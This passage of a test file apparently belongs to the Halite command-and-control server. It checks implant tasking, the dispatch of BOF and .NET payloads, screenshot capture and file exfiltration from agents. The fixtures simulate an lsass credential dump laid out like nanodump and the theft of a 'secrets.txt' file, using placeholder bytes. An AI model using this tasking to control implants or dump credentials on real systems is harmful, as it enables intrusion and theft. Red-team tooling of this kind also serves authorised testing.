    response.status_code.should eq 400 # unknown char
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}","format":5}}))
    response.status_code.should eq 400 # non-string format
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}","format":"z"}}))
    response.status_code.should eq 400 # format without args

    # A nanodump-shaped schema (Int-first, then a string path) is valid:
    # the values stay human-readable strings in the stored args (the
    # implant parses the int fields at pack time).
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}",
                              "args":["812","C:\\\\Temp\\\\lsass.dmp","65536"],
                              "format":"izi"}}))
    response.status_code.should eq 201
    task = JSON.parse(response.body)["task"]
    task["args"].as_h["format"].as_s.should eq "izi" # stored UNCHANGED

    # Dispatch: the format rides TK_PATH (the dotnet-mode precedent) next
    # to the object's RAW bytes and the argv list.
    response = client.post("/api/v1/implant/checkin", implant_headers(agent.key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.tasks.size.should eq 1
    dispatched = parse_task_record(info.tasks[0])
    dispatched.id.should eq task["id"].as_i64
    dispatched.type.should eq "bof"
    dispatched.path.should eq "izi"
    dispatched.args.should eq ["812", "C:\\Temp\\lsass.dmp", "65536"]
  end

  it "manages dotnets (CRUD)" do
    client = api_client
    headers = auth_headers

    # A minimal synthetic "file" (an MZ header + padding) — the CRUD layer
    # treats it as a native image with no .NET version, and unlike bofs there
    # is NO size cap.
    blob = Bytes[0x4d, 0x5a | 0x90] + Bytes.new(128) { |i| i.to_u8 }
    b64 = Base64.strict_encode(blob)

    # Create: metadata comes back (sha256 computed server-side over the
    # exact stored bytes); the raw bytes never ride the JSON.
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"spec-dotnet-crud","data_b64":"#{b64}"}))
    response.status_code.should eq 201
    dotnet = JSON.parse(response.body)["dotnet"]
    dotnet_id = dotnet["id"].as_i64
    dotnet["name"].as_s.should eq "spec-dotnet-crud"
    dotnet["size"].as_i.should eq blob.bytesize
    dotnet["sha256"].as_s.should eq sha256_hex(blob)
    dotnet["dotnet_version"].raw.should be_nil
    dotnet["created_at"].as_s.should_not be_empty
    dotnet.as_h.has_key?("bytes").should be_false

    # A duplicate name/version pair is rejected (strict 409, bof precedent);
    # null versions share one identity bucket.
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"spec-dotnet-crud","data_b64":"#{b64}"}))
    response.status_code.should eq 409

    # The same bytes under a DIFFERENT name are fine.
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"spec-dotnet-clone","data_b64":"#{b64}"}))
    response.status_code.should eq 201
    JSON.parse(response.body)["dotnet"]["sha256"].as_s
      .should eq sha256_hex(blob)
    clone_id = JSON.parse(response.body)["dotnet"]["id"].as_i64

    # Validation: bad base64, empty file, missing name (no size cap —
    # unlike bofs, an oversized payload is ACCEPTED).
    response = client.post("/api/v1/dotnets", headers, %({"name":"x","data_b64":"not-base64!!"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/dotnets", headers, %({"name":"x","data_b64":""}))
    response.status_code.should eq 400
    response = client.post("/api/v1/dotnets", headers, %({"data_b64":"AA=="}))
    response.status_code.should eq 400
    big = Base64.strict_encode(Bytes.new(2 * 1024 * 1024)) # 2 MiB: over the bof cap, fine here
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"x","data_b64":"#{big}"}))
    response.status_code.should eq 201
    client.delete("/api/v1/dotnets/#{JSON.parse(response.body)["dotnet"]["id"].as_i64}", headers)

    # Listing carries metadata only, ordered by name.
    response = client.get("/api/v1/dotnets", headers)
    response.status_code.should eq 200
    listed = JSON.parse(response.body)["dotnets"].as_a
      .select { |d| ["spec-dotnet-crud", "spec-dotnet-clone"].includes?(d["name"].as_s) }
    listed.size.should eq 2
    listed.each do |d|
      d.as_h.has_key?("bytes").should be_false
      d.as_h.has_key?("sha256").should be_true
      d.as_h.has_key?("dotnet_version").should be_true
    end

    # Detail, download (with the payload-style disposition and the ?token=
    # fallback scripts use) and delete.
    response = client.get("/api/v1/dotnets/#{dotnet_id}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["dotnet"]["name"].as_s.should eq "spec-dotnet-crud"

    response = client.get("/api/v1/dotnets/#{dotnet_id}/download", headers)
    response.status_code.should eq 200
    response.body.to_slice.should eq blob
    response.headers["Content-Disposition"]?.should_not be_nil
    response.headers["Content-Disposition"].should contain "spec-dotnet-crud"

    response = HTTP::Client.get(
      "http://127.0.0.1:#{Halite::TEST_PORT}/api/v1/dotnets/#{dotnet_id}/download?token=#{Halite::TEST_TOKEN}")
    response.status_code.should eq 200
    response.body.to_slice.should eq blob

    response = client.delete("/api/v1/dotnets/#{dotnet_id}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["ok"].as_bool.should be_true
    response = client.get("/api/v1/dotnets/#{dotnet_id}", headers)
    response.status_code.should eq 404

    # Unknown ids are 404s everywhere.
    response = client.get("/api/v1/dotnets/999999", headers)
    response.status_code.should eq 404
    response = client.delete("/api/v1/dotnets/999999", headers)
    response.status_code.should eq 404

    client.delete("/api/v1/dotnets/#{clone_id}", headers)
  end

  it "keys dotnet identity by name and .net version" do
    client = api_client
    headers = auth_headers
    name = "spec-dotnet-versioned"
    # .NET Framework 3.5 uses CLR metadata v2.0; .NET Framework 4.x uses v4.0.
    framework35 = DotnetPEFixture.managed("v2.0.50727")
    framework40 = DotnetPEFixture.managed("v4.0.30319")

    response = client.post("/api/v1/dotnets", headers,
      %({"name":"#{name}","data_b64":"#{Base64.strict_encode(framework35)}"}))
    response.status_code.should eq 201
    first = JSON.parse(response.body)["dotnet"]
    first["dotnet_version"].as_s.should eq "v2.0.50727"
    first_id = first["id"].as_i64

    # The same tool name is accepted when its .NET version differs.
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"#{name}","data_b64":"#{Base64.strict_encode(framework40)}"}))
    response.status_code.should eq 201
    second = JSON.parse(response.body)["dotnet"]
    second["dotnet_version"].as_s.should eq "v4.0.30319"
    second_id = second["id"].as_i64

    # Both the version and the null-version bucket remain unique.
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"#{name}","data_b64":"#{Base64.strict_encode(framework40)}"}))
    response.status_code.should eq 409

    response = client.get("/api/v1/dotnets", headers)
    response.status_code.should eq 200
    versions = JSON.parse(response.body)["dotnets"].as_a
      .select { |d| d["name"].as_s == name }
      .map { |d| d["dotnet_version"].raw }
    versions.should eq ["v2.0.50727", "v4.0.30319"]

    client.delete("/api/v1/dotnets/#{first_id}", headers)
    client.delete("/api/v1/dotnets/#{second_id}", headers)
  end

  it "serves parsed PE info for a dotnet" do
    client = api_client
    headers = auth_headers
    blob = DotnetPEFixture.managed("v4.0.30319")

    response = client.post("/api/v1/dotnets", headers,
      %({"name":"spec-dotnet-info","data_b64":"#{Base64.strict_encode(blob)}"}))
    response.status_code.should eq 201
    dotnet_id = JSON.parse(response.body)["dotnet"]["id"].as_i64

    response = client.get("/api/v1/dotnets/#{dotnet_id}/info", headers)
    response.status_code.should eq 200
    body = JSON.parse(response.body)
    body["dotnet"]["id"].as_i64.should eq dotnet_id
    pe = body["pe"]
    pe["valid"].as_bool.should be_true
    pe["managed"].as_bool.should be_true
    pe["machine"].as_s.should eq "x86"
    pe["optional_format"].as_s.should eq "PE32"
    pe["number_of_sections"].as_i.should eq 1
    pe["sections"].as_a.size.should eq 1
    pe["sections"][0]["name"].as_s.should eq ".text"
    pe["imports"].as_a.should be_empty
    pe["exports"]["functions"].as_a.should be_empty
    dotnet = pe["dotnet"]
    dotnet["clr_version"].as_s.should eq "v2.5"
    dotnet["metadata_version"].as_s.should eq "v4.0.30319"

    # A non-PE stored blob still has metadata; its PE view degrades cleanly.
    response = client.post("/api/v1/dotnets", headers,
      %({"name":"spec-dotnet-info-native","data_b64":"#{Base64.strict_encode(Bytes[0x4d, 0x5a] + Bytes.new(128))}"}))
    response.status_code.should eq 201
    native_id = JSON.parse(response.body)["dotnet"]["id"].as_i64
    response = client.get("/api/v1/dotnets/#{native_id}/info", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["pe"]["valid"].as_bool.should be_false

    client.delete("/api/v1/dotnets/#{dotnet_id}", headers)
    client.delete("/api/v1/dotnets/#{native_id}", headers)
    response = client.get("/api/v1/dotnets/#{dotnet_id}/info", headers)
    response.status_code.should eq 404
  end

  it "runs a dotnet task end to end" do
    client = api_client
    headers = auth_headers

    # A synthetic MZ-headed blob: the store/dispatch layers never parse
    # the file (only the implant's executors do), so this exercises the
    # full server-side path — upload, creation-time validation, dispatch
    # with the RAW bytes on TK_DATA.
    file = Bytes[0x4d, 0x5a, 0x90, 0x00] + Bytes.new(64, 0x42_u8)

    response = client.post("/api/v1/dotnets", headers,
      %({"name":"spec-dotnet-e2e","data_b64":"#{Base64.strict_encode(file)}"}))
    response.status_code.should eq 201
    dotnet_id = JSON.parse(response.body)["dotnet"]["id"].as_i64

    agent = Halite.provision_agent("dotnet-agent")
    agent_id = agent.id

    # Creation-time validation: mode required and constrained, exactly
    # one source, the row must exist.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"dotnet","args":{"dotnet_id":#{dotnet_id}}}))
    response.status_code.should eq 400 # missing mode
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"dotnet","args":{"mode":"in-process","dotnet_id":#{dotnet_id}}}))
    response.status_code.should eq 400 # bad mode
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"dotnet","args":{"mode":"inline"}}))
    response.status_code.should eq 400 # missing source
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"dotnet","args":{"mode":"inline","dotnet_id":999999}}))
    response.status_code.should eq 400 # unknown row
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"dotnet","args":{"mode":"inline","dotnet_id":#{dotnet_id},"data_b64":"AA=="}}))
    response.status_code.should eq 400 # both sources

    # The stored dotnet_id reference is accepted; argv rides alongside.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"dotnet","args":{"mode":"subproc","dotnet_id":#{dotnet_id},"args":["-t","spec"]}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Dispatch: the check-in carries the mode on TK_PATH, the file's RAW
    # bytes on TK_DATA (resolved from the dotnets table at dispatch, the
    # bof precedent) and the argv list (repeated TK_ARG).
    response = client.post("/api/v1/implant/checkin", implant_headers(agent.key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.tasks.size.should eq 1
    dispatched = parse_task_record(info.tasks[0])
    dispatched.id.should eq task_id
    dispatched.type.should eq "dotnet"
    dispatched.path.should eq "subproc" # the mode rides TK_PATH
    dispatched.data.should eq file
    dispatched.args.should eq ["-t", "spec"]

    # The implant reports the program's output as the task result (the
    # real executors capture the child's / hosted runtime's streams;
    # here the result is simulated).
    result = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"spec-dotnet: hello from the implant\\r\\n","stderr":""}))
    response = client.post("/api/v1/implant/checkin", implant_headers(agent.key),
      implant_checkin_body(agent_id: agent_id, results: [result]))
    response.status_code.should eq 200
    detail = JSON.parse(client.get("/api/v1/tasks/#{task_id}", headers).body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["stdout"].as_s.should contain "hello from the implant"

    client.delete("/api/v1/dotnets/#{dotnet_id}", headers)
  end

  it "accepts the extended task types" do
    client = api_client
    headers = auth_headers

    agent_id = Halite.provision_agent("extended-types-agent").id

    # ps/privs/cd/screenshot/spawn/spawnas are valid task types too.
    ["ps", "privs", "cd", "screenshot", "spawn", "spawnas"].each do |type|
      response = client.post("/api/v1/agents/#{agent_id}/tasks", headers.dup,
        %({"type":"#{type}","args":{}}))
      response.status_code.should eq 201
      JSON.parse(response.body)["task"]["type"].as_s.should eq type
    end
  end

  it "carries binary results (screenshot data_b64) end to end" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("screenshot-agent")
    agent_id = agent.id
    key = agent.key

    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"screenshot","args":{"format":"jpeg","quality":60}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    parse_implant_reply(response.body).tasks.size.should eq 1

    # The implant reports the capture on the next check-in: RES_DATA is
    # RAW bytes on the wire (this one starts with the JPEG magic), and the
    # REST layer base64-encodes it for the API column.
    capture = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"1920x1080 jpeg, 204800 bytes","stderr":"","data_b64":"///87w=="}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: [capture]))
    response.status_code.should eq 200

    response = client.get("/api/v1/tasks/#{task_id}", headers)
    response.status_code.should eq 200
    detail = JSON.parse(response.body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["data_b64"].as_s.should eq "///87w=="
    detail["result"]["stdout"].as_s.should contain "1920x1080"
  end

  it "serves the screenshots gallery for an agent" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("gallery-agent")
    agent_id = agent.id
    key = agent.key

    # Two captures plus a decoy: a failed screenshot task and a shell task
    # must not show up in the gallery.
    task_ids = [] of Int64
    2.times do |i|
      response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
        %({"type":"screenshot","args":{"format":"png"}}))
      response.status_code.should eq 201
      task_ids << JSON.parse(response.body)["task"]["id"].as_i64
    end
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"screenshot","args":{"format":"png"}}))
    failed_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"shell","args":{"command":"whoami"}}))
    shell_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Dispatch everything, then report: both screenshots done with distinct
    # captures, the third screenshot failed, the shell completed. (The
    # captures are canonical single-byte base64 values: the wire carries
    # them as raw RES_DATA bytes and the REST layer re-encodes strictly.)
    captures = ["AA==", "AQ=="]
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    results = [] of JSON::Any
    task_ids.each_with_index do |tid, i|
      results << JSON.parse(%({"task_id":#{tid},"status":"done","exit_code":0,"data_b64":"#{captures[i]}"}))
    end
    results << JSON.parse(%({"task_id":#{failed_id},"status":"failed","exit_code":1}))
    results << JSON.parse(%({"task_id":#{shell_id},"status":"done","exit_code":0,"stdout":"op"}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: results))
    response.status_code.should eq 200

    # A different agent's screenshots must not leak in.
    other = Halite.provision_agent("gallery-other")
    response = client.post("/api/v1/agents/#{other.id}/tasks", headers,
      %({"type":"screenshot","args":{"format":"png"}}))
    other_task = JSON.parse(response.body)["task"]["id"].as_i64
    client.post("/api/v1/implant/checkin", implant_headers(other.key),
      implant_checkin_body(agent_id: other.id)).status_code.should eq 200
    other_result = JSON.parse(%({"task_id":#{other_task},"status":"done","exit_code":0,"data_b64":"/w=="}))
    client.post("/api/v1/implant/checkin", implant_headers(other.key),
      implant_checkin_body(agent_id: other.id, results: [other_result])).status_code.should eq 200

    # Missing agent_id is a 400.
    response = client.get("/api/v1/screenshots", headers)
    response.status_code.should eq 400

    response = client.get("/api/v1/screenshots?agent_id=#{agent_id}", headers)
    response.status_code.should eq 200
    shots = JSON.parse(response.body)["screenshots"].as_a
    shots.size.should eq 2 # newest first; failed task and shell excluded
    shots.map { |s| s["task_id"].as_i64 }.should eq [task_ids[1], task_ids[0]]
    shots.map { |s| s["data_b64"].as_s }.to_set.should eq(Set.new(captures))
    shots.each do |s|
      s["agent_id"].as_s.should eq agent_id
      s["completed_at"].raw.should_not be_nil
    end

    # The other agent sees only its own capture.
    response = client.get("/api/v1/screenshots?agent_id=#{other.id}", headers)
    response.status_code.should eq 200
    other_shots = JSON.parse(response.body)["screenshots"].as_a
    other_shots.size.should eq 1
    other_shots[0]["task_id"].as_i64.should eq other_task
  end

  it "records downloaded files and serves them back" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("downloads-agent")
    agent_id = agent.id
    key = agent.key

    # Two downloads plus decoys: a failed download task, an empty-file
    # download and a shell task. The first two land with contents; the
    # empty one has no RES_DATA at all (the implant omits it for a zero-
    # length file) and must still record as a size-0 row. (Windows paths
    # need doubled backslashes in the JSON text.)
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"download","args":{"path":"C:\\\\Users\\\\pub\\\\secrets.txt"}}))
    response.status_code.should eq 201
    first_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"download","args":{"path":"/tmp/report.pdf"}}))
    response.status_code.should eq 201
    second_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"download","args":{"path":"C:\\\\Windows\\\\empty.log"}}))
    empty_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"download","args":{"path":"C:\\\\Windows\\\\win.ini"}}))
    failed_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"shell","args":{"command":"whoami"}}))
    shell_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Dispatch everything, then report: the first two downloads done with
    # distinct contents, the empty one done without data, the third
    # failed, the shell completed. (The contents are ASCII so the
    # response bodies round-trip through the spec's String comparison.)
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    # checkin_task_limit is 4: the fifth task waits for the next check-in
    # (its result still ingests — queued tasks accept results too).
    parse_implant_reply(response.body).tasks.size.should eq 4

    file_a = "secrets from the pub directory" # 30 bytes
    file_b = "%PDF-1.4"                       # 8 bytes
    results = [] of JSON::Any
    results << JSON.parse(%({"task_id":#{first_id},"status":"done","exit_code":0,"stdout":"downloaded 30 bytes","data_b64":"#{Base64.strict_encode(file_a)}"}))
    results << JSON.parse(%({"task_id":#{second_id},"status":"done","exit_code":0,"stdout":"downloaded 8 bytes","data_b64":"#{Base64.strict_encode(file_b)}"}))
    results << JSON.parse(%({"task_id":#{empty_id},"status":"done","exit_code":0}))
    results << JSON.parse(%({"task_id":#{failed_id},"status":"failed","exit_code":1}))
    results << JSON.parse(%({"task_id":#{shell_id},"status":"done","exit_code":0,"stdout":"op"}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: results))
    response.status_code.should eq 200

    # Missing agent_id is a 400; unknown rows 404.
    response = client.get("/api/v1/downloads", headers)
    response.status_code.should eq 400
    client.get("/api/v1/downloads/999999", headers).status_code.should eq 404
    client.get("/api/v1/downloads/999999/download", headers).status_code.should eq 404

    # The list: newest first, failed download and shell excluded, metadata
    # only (no bytes ride the list). The filename is the remote path's
    # basename (Windows and POSIX separators alike).
    response = client.get("/api/v1/downloads?agent_id=#{agent_id}", headers)
    response.status_code.should eq 200
    downloads = JSON.parse(response.body)["downloads"].as_a
    downloads.size.should eq 3
    # Rows insert in result-ingestion order (first, second, empty) and the
    # list is newest-first, so the order reverses.
    downloads.map { |d| d["task_id"].as_i64 }.should eq [empty_id, second_id, first_id]
    downloads.each do |d|
      d["agent_id"].as_s.should eq agent_id
      d["path"].raw.should_not be_nil
      d["bytes"]?.try(&.raw).should be_nil # metadata only: bytes never ride the list
    end
    downloads[0]["filename"].as_s.should eq "empty.log"
    downloads[0]["size"].as_i.should eq 0
    downloads[0]["sha256"].as_s.should eq sha256_hex(Bytes.empty)
    downloads[1]["filename"].as_s.should eq "report.pdf"
    downloads[1]["path"].as_s.should eq "/tmp/report.pdf"
    downloads[1]["size"].as_i.should eq 8
    downloads[1]["sha256"].as_s.should eq sha256_hex(file_b.to_slice)
    downloads[2]["filename"].as_s.should eq "secrets.txt"
    downloads[2]["path"].as_s.should eq "C:\\Users\\pub\\secrets.txt"
    downloads[2]["size"].as_i.should eq 30
    downloads[2]["sha256"].as_s.should eq sha256_hex(file_a.to_slice)

    # The detail endpoint serves the same metadata (bytes never ride JSON).
    detail_id = downloads[1]["id"].as_i64
    response = client.get("/api/v1/downloads/#{detail_id}", headers)
    response.status_code.should eq 200
    detail = JSON.parse(response.body)["download"]
    detail["task_id"].as_i64.should eq second_id
    detail["filename"].as_s.should eq "report.pdf"
    detail["sha256"].as_s.should eq sha256_hex(file_b.to_slice)

    # The /download endpoint streams the raw bytes back.
    response = client.get("/api/v1/downloads/#{detail_id}/download", headers)
    response.status_code.should eq 200
    response.headers["Content-Type"].should eq "application/octet-stream"
    response.body.should eq file_b

    # A re-reported result (a re-run download) refreshes the row instead
    # of duplicating it.
    refreshed = "refreshed contents" # 18 bytes
    results = [] of JSON::Any
    results << JSON.parse(%({"task_id":#{first_id},"status":"done","exit_code":0,"stdout":"downloaded 18 bytes","data_b64":"#{Base64.strict_encode(refreshed)}"}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: results))
    response.status_code.should eq 200
    downloads = JSON.parse(client.get("/api/v1/downloads?agent_id=#{agent_id}", headers).body)["downloads"].as_a
    downloads.size.should eq 3
    first = downloads.find { |d| d["task_id"].as_i64 == first_id }.not_nil!
    first["size"].as_i.should eq 18
    first["sha256"].as_s.should eq sha256_hex(refreshed.to_slice)
    response = client.get("/api/v1/downloads/#{first["id"].as_i64}/download", headers)
    response.body.should eq refreshed

    # A different agent's downloads must not leak in.
    other = Halite.provision_agent("downloads-other")
    response = client.post("/api/v1/agents/#{other.id}/tasks", headers,
      %({"type":"download","args":{"path":"/tmp/other.txt"}}))
    response.status_code.should eq 201
    other_task = JSON.parse(response.body)["task"]["id"].as_i64
    client.post("/api/v1/implant/checkin", implant_headers(other.key),
      implant_checkin_body(agent_id: other.id)).status_code.should eq 200
    other_result = JSON.parse(%({"task_id":#{other_task},"status":"done","exit_code":0,"data_b64":"b3RoZXI="}))
    client.post("/api/v1/implant/checkin", implant_headers(other.key),
      implant_checkin_body(agent_id: other.id, results: [other_result])).status_code.should eq 200
    response = client.get("/api/v1/downloads?agent_id=#{other.id}", headers)
    response.status_code.should eq 200
    other_downloads = JSON.parse(response.body)["downloads"].as_a
    other_downloads.size.should eq 1
    other_downloads[0]["filename"].as_s.should eq "other.txt"
  end

  it "records a BOF-exfiltrated file (CALLBACK_FILE*) as a download" do
    client = api_client
    headers = auth_headers

    agent = Halite.provision_agent("bof-exfil-agent")
    agent_id = agent.id
    key = agent.key

    # Three bof tasks: one whose result reports an exfiltrated file with a
    # full Windows path name, one that only printed output (no RES_DATA),
    # and one that exfiltrated without naming the file (generated fallback
    # name). The objects are placeholder bytes - only the results matter
    # here (the implant never runs in a spec).
    obj_b64 = Base64.strict_encode(Bytes[0x4d, 0x5a, 0x00, 0x01])
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}","args":["-s","1234"]}}))
    response.status_code.should eq 201
    exfil_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}"}}))
    response.status_code.should eq 201
    print_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"bof","args":{"data_b64":"#{obj_b64}"}}))
    response.status_code.should eq 201
    noname_id = JSON.parse(response.body)["task"]["id"].as_i64

    # Report all three in one check-in (queued tasks accept results, so no
    # dispatch round is needed). The exfil result carries the RES_FILENAME
    # name + RES_DATA payload a CALLBACK_FILE* exfil produces.
    dump = "MDMP-based lsass dump (spec fixture)"
    results = [] of JSON::Any
    results << JSON.parse(%({"task_id":#{exfil_id},"status":"done","exit_code":0,
                             "stdout":"[+] dumped pid 1234",
                             "filename":"C:\\\\Windows\\\\Temp\\\\lsass-1234.dmp",
                             "data_b64":"#{Base64.strict_encode(dump)}"}))
    results << JSON.parse(%({"task_id":#{print_id},"status":"done","exit_code":0,
                             "stdout":"[+] no file exfil"}))
    results << JSON.parse(%({"task_id":#{noname_id},"status":"done","exit_code":0,
                             "stdout":"[+] dumped",
                             "data_b64":"#{Base64.strict_encode(dump)}"}))
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: results))
    response.status_code.should eq 200

    # Only the two results that carried a payload land in `downloads`; the
    # printed-only bof records nothing. The stored name is the basename of
    # the BOF-reported path (Windows separators); the unnamed exfil falls
    # back to a generated name.
    response = client.get("/api/v1/downloads?agent_id=#{agent_id}", headers)
    response.status_code.should eq 200
    downloads = JSON.parse(response.body)["downloads"].as_a
    downloads.size.should eq 2
    # Rows insert in result-ingestion order (exfil, noname) and the list is
    # newest-first (ORDER BY id DESC), so the order reverses.
    downloads.map { |d| d["task_id"].as_i64 }.should eq [noname_id, exfil_id]
    downloads[0]["filename"].as_s.should eq "bof_#{noname_id}.bin"
    downloads[1]["filename"].as_s.should eq "lsass-1234.dmp"
    downloads[1]["path"].as_s.should eq "C:\\Windows\\Temp\\lsass-1234.dmp"
    downloads[1]["size"].as_i.should eq dump.bytesize
    downloads[1]["sha256"].as_s.should eq sha256_hex(dump.to_slice)

    # The bytes stream back like any download.
    response = client.get("/api/v1/downloads/#{downloads[1]["id"].as_i64}/download", headers)
    response.status_code.should eq 200
    response.body.should eq dump
  end

  it "pushes events to WebSocket clients" do
    client = api_client
    headers = auth_headers

    agent_id = Halite.provision_agent("ws-agent").id

    channel = Channel(String).new
    ws = HTTP::WebSocket.new(URI.parse("ws://127.0.0.1:#{Halite::TEST_PORT}/api/v1/ws?token=#{Halite::TEST_TOKEN}"))
    ws.on_message { |message| channel.send(message) }
    spawn { ws.run }

    # Let the handshake finish before triggering an event.
    sleep 250.milliseconds

    client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"sleep","args":{"seconds":5,"jitter":0}}))

    # Race the event against a 3s timer (Crystal has no channel timeout).
    timer = Channel(Nil).new
    spawn do
      sleep 3.seconds
      timer.send(nil)
    end
    message = nil
    select
    when msg = channel.receive
      message = msg
    when timer.receive
      fail "no websocket event within 3s"
    end
    event = JSON.parse(message)
    event["type"].as_s.should eq "task_created"
    event["task"]["agent_id"].as_s.should eq agent_id

    ws.close
  end

  it "manages listeners" do
    client = api_client
    headers = auth_headers
    port = Halite::TEST_LISTENER_PORT

    # Create: the socket binds immediately, so the record reports live status.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-main","host":"127.0.0.1","port":#{port},"sleep":45,"jitter":10,"notes":"spec"}))
    response.status_code.should eq 201
    listener = JSON.parse(response.body)["listener"]
    listener_id = listener["id"].as_s
    listener["name"].as_s.should eq "spec-main"
    listener["host"].as_s.should eq "127.0.0.1"
    listener["port"].as_i.should eq port
    listener["sleep"].as_i.should eq 45
    listener["jitter"].as_i.should eq 10
    listener["enabled"].as_bool.should be_true
    listener["listening"].as_bool.should be_true
    listener["bind_error"].raw.should be_nil
    listener["agent_count"].as_i.should eq 0
    listener["payload_count"].as_i.should eq 0

    # The socket answers the implant path (empty body -> 400) and 404s the rest.
    response = HTTP::Client.post("http://127.0.0.1:#{port}/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"}, Bytes.empty)
    response.status_code.should eq 400
    response = HTTP::Client.get("http://127.0.0.1:#{port}/api/v1/agents")
    response.status_code.should eq 404

    # Validation.
    response = client.post("/api/v1/listeners", headers, %({"host":"127.0.0.1","port":#{port + 100}}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers, %({"name":"x","port":#{port + 100}}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers, %({"name":"x","host":"127.0.0.1"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"x","host":"bad host","port":#{port + 100}}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"x","host":"127.0.0.1","port":0}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"x","host":"127.0.0.1","port":70000}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"x","host":"127.0.0.1","port":#{port + 100},"sleep":0}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"x","host":"127.0.0.1","port":#{port + 100},"jitter":101}))
    response.status_code.should eq 400

    # Duplicate names are rejected.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-main","host":"127.0.0.1","port":#{port + 100}}))
    response.status_code.should eq 409

    # Bind conflict: the row is kept, status reports the failure.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-conflict","host":"127.0.0.1","port":#{port}}))
    response.status_code.should eq 201
    conflict = JSON.parse(response.body)["listener"]
    conflict_id = conflict["id"].as_s
    conflict["listening"].as_bool.should be_false
    conflict["bind_error"].as_s.should_not be_empty
    # The original listener still holds the port.
    response = client.get("/api/v1/listeners/#{listener_id}", headers)
    JSON.parse(response.body)["listener"]["listening"].as_bool.should be_true

